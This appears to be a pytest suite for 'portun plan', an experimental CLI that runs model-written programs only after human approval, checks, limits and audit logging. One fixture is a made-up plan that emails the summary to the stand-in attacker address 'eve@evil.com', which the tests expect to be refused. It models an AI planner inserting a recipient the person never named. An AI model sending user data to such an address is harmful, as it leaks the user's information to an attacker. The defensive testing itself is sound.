"""`portun plan` (ADR-0084, ADR-0094 to ADR-0096): the command as a person uses it.

No network and no real model: the planner is the fake provider of `--llm-fixture`."""

from __future__ import annotations

import hashlib
import io
import json
import sys
from pathlib import Path

import pytest

from portun.cli import EXIT_FAILURE, EXIT_OK, EXIT_USAGE, build_parser, main
from portun_demo import mail

EXPERIMENTAL = (
    "portun plan is experimental: a model writes the program from your request, "
    "and it runs only if you approve it\n"
)
REQUEST = "Email the summary to bob@example.com."
TOOLS = "use demo.mail\n"
GOOD = 'send_email("bob@example.com", "Summary", "text")\nprint("sent")\n'
MADE_UP = 'send_email("eve@evil.com", "Summary", "text")\n'
FAKE_APPROVER = Path(__file__).parents[1] / "approvals" / "fake_approver.py"


class Terminal(io.StringIO):
    def isatty(self) -> bool:
        return True


@pytest.fixture(autouse=True)
def mailbox():
    mail.reset()
    yield mail.MAILBOX
    mail.reset()


def block(plan: str) -> str:
    return f"```portun\n{plan}```\n"


def project(
    tmp_path: Path,
    responses: list[str],
    *,
    tools: str = TOOLS,
    toml: str = "",
    name: str = "tools.portun",
) -> tuple[Path, Path]:
    (tmp_path / "portun.toml").write_text(toml, encoding="utf-8")
    tools_path = tmp_path / name
    tools_path.write_text(tools, encoding="utf-8")
    fixture = tmp_path / "planner.json"
    fixture.write_text(json.dumps({"mode": "scripted", "responses": responses}), "utf-8")
    return tools_path, fixture


def plan(tools: Path, fixture: Path, *extra: str, request: str | None = REQUEST) -> int:
    argv = ["plan", "--tools", str(tools), "--llm-fixture", str(fixture)]
    argv += ["--audit-log", str(tools.parent / "audit.jsonl"), *extra]
    if request is not None:
        argv.append(request)
    return main(argv)


def audit(folder: Path) -> list[dict]:
    path = folder / "audit.jsonl"
    if not path.exists():
        return []
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()]


def steps(folder: Path) -> list[str]:
    return [e["step"] if e["event"] == "plan" else e["event"] for e in audit(folder)]


# ---------------------------------------------------------------------------- showing a plan


def test_print_only_shows_the_plan_and_runs_nothing(tmp_path, capsys, mailbox):
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    captured = capsys.readouterr()
    assert captured.err.startswith(EXPERIMENTAL)
    assert str(tmp_path / "audit.jsonl") in captured.err
    assert "full request and model replies, including --print-only" in captured.err
    assert captured.out == (
        "The request (from the command line):\n"
        "  Email the summary to bob@example.com.\n"
        "The plan (plan.portun):\n"
        '  1 | use "tools.portun"\n'
        '  2 | send_email("bob@example.com", "Summary", "text")\n'
        '  3 | print("sent")\n'
        "Sinks it can call:\n"
        "  send_email (external): line 2\n"
        "Values the person named (rule 5):\n"
        '  line 2: send_email(to="bob@example.com")\n'
        '    "bob@example.com" (line 2): word for word in the request: '
        '"Email the summary to «bob@example.com»."\n'
        "human.approve calls in the plan: 0\n"
        "human.confirm calls in the plan: 0\n"
        "human.choose calls in the plan: 0\n"
        "Limits: 10 sink calls, 25 model calls, 10000 steps ([plan] in portun.toml)\n"
    )
    assert mailbox.outbox == []
    assert steps(tmp_path) == ["request", "attempt", "printed"]
    program = 'use "tools.portun"\n' + GOOD
    printed = audit(tmp_path)[-1]
    assert printed["program_sha256"] == hashlib.sha256(program.encode()).hexdigest()


def test_the_planner_is_told_the_names_of_the_named_lists_only(tmp_path, monkeypatch, mailbox):
    """ADR-0098: the names of [allowlists] are in the prompt; the values of the lists and the
    paths of their files are not, because the lists are private."""
    from portun.plan import planner

    prompts: list[str] = []
    real = planner.build_prompt

    def recording(*args, **kwargs):
        prompts.append(real(*args, **kwargs))
        return prompts[-1]

    monkeypatch.setattr(planner, "build_prompt", recording)
    lists = tmp_path / "lists"
    lists.mkdir()
    (lists / "people-q7.txt").write_text("carol.q7@example.net\n", encoding="utf-8")
    (lists / "banks-q7.txt").write_text("GB33BUKB20201555555555\n", encoding="utf-8")
    toml = '[allowlists]\npeople = "lists/people-q7.txt"\nbanks = "lists/banks-q7.txt"\n'
    tools, fixture = project(tmp_path, [block(GOOD)], toml=toml)
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    (prompt,) = prompts
    assert "- banks\n- people\n" in prompt
    assert 'allowlist.match(x, allowlist.named("banks"))' in prompt
    for private in ("carol.q7@example.net", "GB33BUKB20201555555555", "people-q7", "banks-q7"):
        assert private not in prompt
    assert audit(tmp_path)[0]["allowlists"] == ["banks", "people"]


def test_print_only_escapes_what_stdout_cannot_encode(tmp_path, monkeypatch, mailbox):
    """The marks around a value of the request are not ASCII. A stdout that cannot encode
    them (an ASCII locale, a file on a Windows code page without them) gets a backslash
    escape, as stderr does, instead of a traceback in place of the summary."""
    tools, fixture = project(tmp_path, [block(GOOD)])
    raw = io.BytesIO()
    monkeypatch.setattr(sys, "stdout", io.TextIOWrapper(raw, encoding="ascii", newline="\n"))
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    sys.stdout.flush()
    shown = raw.getvalue().decode("ascii")
    assert '"Email the summary to \\xabbob@example.com\\xbb."\n' in shown
    assert shown.endswith(
        "Limits: 10 sink calls, 25 model calls, 10000 steps ([plan] in portun.toml)\n"
    )
    assert mailbox.outbox == []


def test_the_plan_is_named_generated_plan_next_to_a_tools_file_named_plan(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(GOOD)], name="plan.portun")
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    out = capsys.readouterr().out
    assert "The plan (generated-plan.portun):\n" in out
    assert '  1 | use "plan.portun"\n' in out


# ---------------------------------------------------------------------------- approving it


def test_without_a_terminal_the_plan_is_not_approved_and_does_not_run(
    tmp_path, capsys, monkeypatch, mailbox
):
    monkeypatch.setattr("sys.stdin", io.StringIO("y\n"))  # not a terminal: never read
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tools, fixture) == EXIT_FAILURE
    err = capsys.readouterr().err
    assert err.startswith(EXPERIMENTAL)
    assert "The plan (plan.portun):\n" in err
    assert "Run this plan?" not in err  # nobody to ask
    assert "  denied: there is no terminal to ask\n" in err
    assert err.endswith("error: the plan did not run: it was not approved\n")
    assert mailbox.outbox == []
    approval = audit(tmp_path)[-1]
    assert (approval["step"], approval["decision"]) == ("approval", "denied")


def test_on_a_terminal_yes_runs_the_plan(tmp_path, capsys, monkeypatch, mailbox):
    monkeypatch.setattr("sys.stdin", Terminal("y\n"))
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_OK
    captured = capsys.readouterr()
    assert captured.out == "sent\n"
    assert "Run this plan? [y/N] " in captured.err
    assert mailbox.outbox == [{"to": "bob@example.com", "subject": "Summary", "body": "text"}]
    assert steps(tmp_path) == ["request", "attempt", "approval", "sink", "result"]
    approval = audit(tmp_path)[2]
    assert approval["decision"] == "approved"
    assert approval["by"] == "terminal"


@pytest.mark.parametrize("typed", ["n\n", "\n", "yes please\n", "a\n", ""])
def test_anything_but_yes_on_the_terminal_refuses_the_plan(tmp_path, capsys, monkeypatch, typed):
    monkeypatch.setattr("sys.stdin", Terminal(typed))
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tools, fixture) == EXIT_FAILURE
    assert capsys.readouterr().err.endswith("error: the plan did not run: it was not approved\n")


def test_approvals_deny_refuses_the_plan(tmp_path, capsys, mailbox):
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tools, fixture, "--approvals", "deny") == EXIT_FAILURE
    assert capsys.readouterr().err.endswith("error: the plan did not run: it was not approved\n")
    assert mailbox.outbox == []


def test_no_option_skips_the_approval():
    parser = build_parser()
    for flag in (
        "--yes",
        "-y",
        "--approve",
        "--auto-approve",
        "--no-approval",
        "--skip-approval",
        "--skip-check",
        "--unchecked",
        "--force",
        "--no-confirm",
    ):
        with pytest.raises(SystemExit):
            parser.parse_args(["plan", "--tools", "t.portun", flag, "x"])


def test_the_help_says_it_is_experimental_and_warns_about_untrusted_requests(capsys):
    with pytest.raises(SystemExit):
        build_parser().parse_args(["plan", "--help"])
    out = " ".join(capsys.readouterr().out.split())
    assert "experimental" in out
    assert (
        "Text you pass as the request, on the command line or in a file, gets your trust: "
        "never pass text that someone else wrote (an email, a web page, a file you were sent)"
    ) in out


def test_the_approval_command_gets_a_plan_request(tmp_path, capsys, monkeypatch, mailbox):
    monkeypatch.setenv("FAKE_APPROVER_LOG", str(tmp_path / "approver.jsonl"))
    toml = (
        f"[approvals]\ncommand = '{sys.executable}'\nargs = ['{FAKE_APPROVER}', 'yes']\n"
        'env = ["FAKE_APPROVER_LOG"]\ntimeout = 30\n'
    )
    tools, fixture = project(tmp_path, [block(GOOD)], toml=toml)
    assert plan(tools, fixture, "--approvals", "command") == EXIT_OK
    lines = (tmp_path / "approver.jsonl").read_text(encoding="utf-8").splitlines()
    request = json.loads(lines[0])["request"]
    program = 'use "tools.portun"\n' + GOOD
    sha = hashlib.sha256(program.encode()).hexdigest()
    assert request["version"] == 6
    assert request["kind"] == "plan"
    assert request["program"] == {"path": "plan.portun", "sha256": sha}
    assert request["plan"]["text"] == program
    assert request["plan"]["sha256"] == sha
    assert request["plan"]["request"] == {"text": REQUEST, "origin": "the command line"}
    assert request["plan"]["summary"]["sinks"][0]["function"] == "send_email"
    [value] = request["plan"]["summary"]["values"]
    assert value["origins"][0]["excerpts"] == ["Email the summary to «bob@example.com»."]
    assert request["prompt"] == "Run this plan?"
    assert mailbox.outbox[0]["to"] == "bob@example.com"


def test_human_approve_in_the_plan_still_goes_to_the_person(tmp_path, capsys, monkeypatch):
    monkeypatch.setattr("sys.stdin", Terminal("y\nn\n"))
    asking = 'to = human.approve("bob@example.com", reason="Send to Bob?")\n'
    asking += 'send_email(to, "Summary", "text")\n'
    tools, fixture = project(tmp_path, [block(asking)])
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_FAILURE
    err = capsys.readouterr().err
    assert "Send to Bob?" in err
    assert "error[R314]: approval denied" in err


# ---------------------------------------------------------------------------- the planner


def test_a_plan_refused_twice_does_not_run(tmp_path, capsys, mailbox):
    tools, fixture = project(tmp_path, [block(MADE_UP), block(MADE_UP), block(GOOD)])
    assert plan(tools, fixture, "--print-only") == EXIT_FAILURE
    captured = capsys.readouterr()
    assert captured.out == ""
    assert "error[S022]: value of a plan not named by the person" in captured.err
    assert captured.err.endswith(
        "error: the plan did not run: neither of the planner's 2 attempts passed the check\n"
    )
    assert steps(tmp_path) == ["request", "attempt", "attempt"]
    assert mailbox.outbox == []


def test_the_second_attempt_is_taken_when_it_passes(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(MADE_UP), block(GOOD)])
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    assert [e.get("decision") for e in audit(tmp_path)] == [None, "refused", "accepted", None]


def test_the_program_s_own_model_calls_are_not_the_planner(tmp_path, capsys, monkeypatch):
    monkeypatch.setattr("sys.stdin", Terminal("y\n"))
    asking = 'print(llm.ask("Write a greeting."))\n'
    tools, fixture = project(tmp_path, [block(asking), "Hello!"])
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_OK
    assert capsys.readouterr().out == "Hello!\n"
    assert steps(tmp_path) == ["request", "attempt", "approval", "llm"]


def test_a_plan_that_fails_after_reading_data_is_not_planned_again(
    tmp_path, capsys, monkeypatch, mailbox
):
    """Rule 1: once the program runs, nothing goes back to the planner, and a run that fails
    stops."""
    monkeypatch.setattr("sys.stdin", Terminal("y\n"))
    reading = (
        "emails = read_inbox(3)\n"
        'to = human.approve(emails[0].sender, reason="Reply to this sender?")\n'
        'send_email(to, "Re", "text")\n'
    )
    tools, fixture = project(tmp_path, [block(reading), block(GOOD)])
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_FAILURE
    assert "error[R314]: approval denied" in capsys.readouterr().err
    assert steps(tmp_path) == ["request", "attempt", "approval", "declassify"]
    assert mailbox.outbox == []


def test_without_a_model_the_command_is_a_usage_error(tmp_path, capsys):
    tools, _ = project(tmp_path, [])
    argv = ["plan", "--tools", str(tools), REQUEST]
    assert main(argv) == EXIT_USAGE
    assert capsys.readouterr().err.endswith(
        "error: portun plan needs a model: pass --llm-fixture PATH, or set [llm] provider "
        'to "anthropic" or "openai" in portun.toml\n'
    )


# ---------------------------------------------------------------------------- the request


def test_the_request_can_come_from_a_file(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(GOOD)])
    request = tmp_path / "request.txt"
    request.write_text(REQUEST + "\n", encoding="utf-8")
    code = plan(tools, fixture, "--print-only", "--request-file", str(request), request=None)
    assert code == EXIT_OK
    out = capsys.readouterr().out
    assert out.startswith(f"The request (from the file {request.as_posix()}):\n  {REQUEST}\n")


@pytest.mark.parametrize(
    ("extra", "given", "message"),
    [
        ((), None, "portun plan needs a request: give it as an argument or with --request-file"),
        (
            ("--request-file", "r.txt"),
            REQUEST,
            "give the request as an argument or with --request-file, not both",
        ),
        ((), "   ", "the request is empty"),
    ],
)
def test_a_missing_or_doubled_request_is_a_usage_error(tmp_path, capsys, extra, given, message):
    tools, fixture = project(tmp_path, [block(GOOD)])
    (tmp_path / "r.txt").write_text(REQUEST, encoding="utf-8")
    monkeypatch_cwd = tmp_path
    extra = tuple(str(monkeypatch_cwd / e) if e == "r.txt" else e for e in extra)
    assert plan(tools, fixture, *extra, request=given) == EXIT_USAGE
    assert capsys.readouterr().err.endswith(f"error: {message}\n")
    assert audit(tmp_path) == []


# ---------------------------------------------------------------------------- the tools file


def test_a_tools_file_with_errors_is_a_usage_error_and_no_model_is_asked(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(GOOD)], tools='use demo.mail\nprint("hi")\n')
    assert plan(tools, fixture, "--print-only") == EXIT_USAGE
    err = capsys.readouterr().err
    assert "error[E215]: a loaded file only declares records and extern functions" in err
    assert err.endswith("error: the tools file has errors; no plan was written\n")
    assert audit(tmp_path) == []


def test_a_missing_tools_file_is_a_usage_error(tmp_path, capsys):
    _, fixture = project(tmp_path, [block(GOOD)])
    assert plan(tmp_path / "missing.portun", fixture) == EXIT_USAGE
    assert "error: cannot read" in capsys.readouterr().err


def test_the_tools_file_may_use_files_one_level_deep(tmp_path, capsys):
    (tmp_path / "more.portun").write_text(
        'extern python "portun_demo.mail":\n'
        "    @sink(external)\n"
        "    def send_email(to: dest[str], subject: str, body: str) -> None\n",
        encoding="utf-8",
    )
    tools, fixture = project(tmp_path, [block(GOOD)], tools='use "more.portun"\n')
    assert plan(tools, fixture, "--print-only") == EXIT_OK
    capsys.readouterr()
    (tmp_path / "more.portun").write_text("use std.http\n", encoding="utf-8")
    assert plan(tools, fixture, "--print-only") == EXIT_USAGE
    assert "error[E215]" in capsys.readouterr().err


def test_the_limits_of_portun_toml_are_shown_and_kept(tmp_path, capsys, monkeypatch, mailbox):
    monkeypatch.setattr("sys.stdin", Terminal("y\n"))
    loop = 'for i in range(3):\n    send_email("bob@example.com", "Summary", "text")\n'
    tools, fixture = project(tmp_path, [block(loop)], toml="[plan]\nmax_sink_calls = 2\n")
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_FAILURE
    err = capsys.readouterr().err
    assert "Limits: 2 sink calls, 25 model calls, 10000 steps ([plan] in portun.toml)\n" in err
    assert "error[R321]: the plan reached its limit of 2 sink calls" in err
    assert len(mailbox.outbox) == 2


def test_an_invalid_plan_section_is_a_usage_error(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(GOOD)], toml="[plan]\nmax_steps = 0\n")
    assert plan(tools, fixture, "--print-only") == EXIT_USAGE
    assert "[plan] max_steps must be a whole number from 1 to 1000000" in capsys.readouterr().err


def test_missing_log_folder_stops_cleanly(tmp_path, capsys, mailbox):
    tools, fixture = project(tmp_path, [block(GOOD)])
    assert (
        plan(tools, fixture, "--print-only", "--audit-log", str(tmp_path / "missing/audit.jsonl"))
        == EXIT_FAILURE
    )
    err = capsys.readouterr().err
    assert "error[R315]: cannot write the audit log" in err
    assert "Traceback" not in err
    assert not mailbox.outbox


def test_model_failure_records_attempt_duration_without_inventing_usage(tmp_path):
    tools, fixture = project(tmp_path, [block(MADE_UP)])
    assert plan(tools, fixture, "--print-only") == EXIT_FAILURE
    failed = audit(tmp_path)[-1]
    assert (failed["step"], failed["decision"]) == ("attempt", "failed")
    assert failed["duration_ms"] >= 0
    assert "input_tokens" not in failed
    assert "output_tokens" not in failed


def test_approved_plan_still_needs_a_choice_and_marks_external_output(
    tmp_path, monkeypatch, mailbox
):
    asking = (
        'to = human.choose(my_contacts(), reason="Recipient?", other=True)\n'
        'send_email(to, "Summary", "text")\n'
        "print(read_inbox(1)[0].sender)\n"
    )
    tools, fixture = project(tmp_path, [block(asking)])
    screen, log = Terminal(), io.StringIO()
    monkeypatch.setattr("sys.stdin", Terminal("y\no\nnew@example.org\n"))
    monkeypatch.setattr("sys.stderr", screen)
    monkeypatch.setattr("sys.stdout", log)
    assert plan(tools, fixture, "--mark-untrusted") == EXIT_OK
    assert "human.choose calls in the plan: 1\n" in screen.getvalue()
    assert log.getvalue().startswith("│ [from read_inbox()] ")
    assert [item["to"] for item in mailbox.outbox] == ["new@example.org"]
    assert steps(tmp_path) == ["request", "attempt", "approval", "declassify", "sink", "result"]


def test_operator_counts_planning_retries(tmp_path, capsys):
    tools, fixture = project(tmp_path, ["invalid", block(GOOD)], toml="[limits]\nmax_llm_calls=1")
    assert plan(tools, fixture, "--print-only") == EXIT_FAILURE
    assert capsys.readouterr().err.endswith(
        "error: R324: operator limit reached: limits.max_llm_calls would exceed 1\n"
    )
    assert steps(tmp_path) == ["request", "attempt", "operator"]
    assert audit(tmp_path)[-1]["counters"]["llm_calls"] == 1


def test_operator_planner_prompt_and_dispatch(tmp_path, monkeypatch, mailbox):
    from portun.runtime.llm import ScriptedLLM

    fake = ScriptedLLM([block(GOOD)])
    monkeypatch.setattr("portun.cli._llm", lambda *args, **kwargs: fake)
    monkeypatch.setattr("sys.stdin", Terminal("y\n"))
    tools, fixture = project(
        tmp_path, [], toml='[policy]\nallowed_sinks=["external"]\n[limits]\nmax_sink_calls=0'
    )
    assert plan(tools, fixture, "--approvals", "interactive") == EXIT_FAILURE
    assert "allowed_sinks=[external]" in fake.prompts[0]
    assert "unavailable" in fake.prompts[0]
    assert audit(tmp_path)[-1]["counters"]["llm_calls"] == 1
    assert mailbox.outbox == []


def test_policy_preflight_precedes_planning(tmp_path, capsys):
    tools, fixture = project(tmp_path, [block(GOOD)], toml="[policy]\nallowed_sinks=[]")
    assert plan(tools, fixture, "--print-only") == EXIT_USAGE
    assert "S026" in capsys.readouterr().err
    assert not audit(tmp_path)
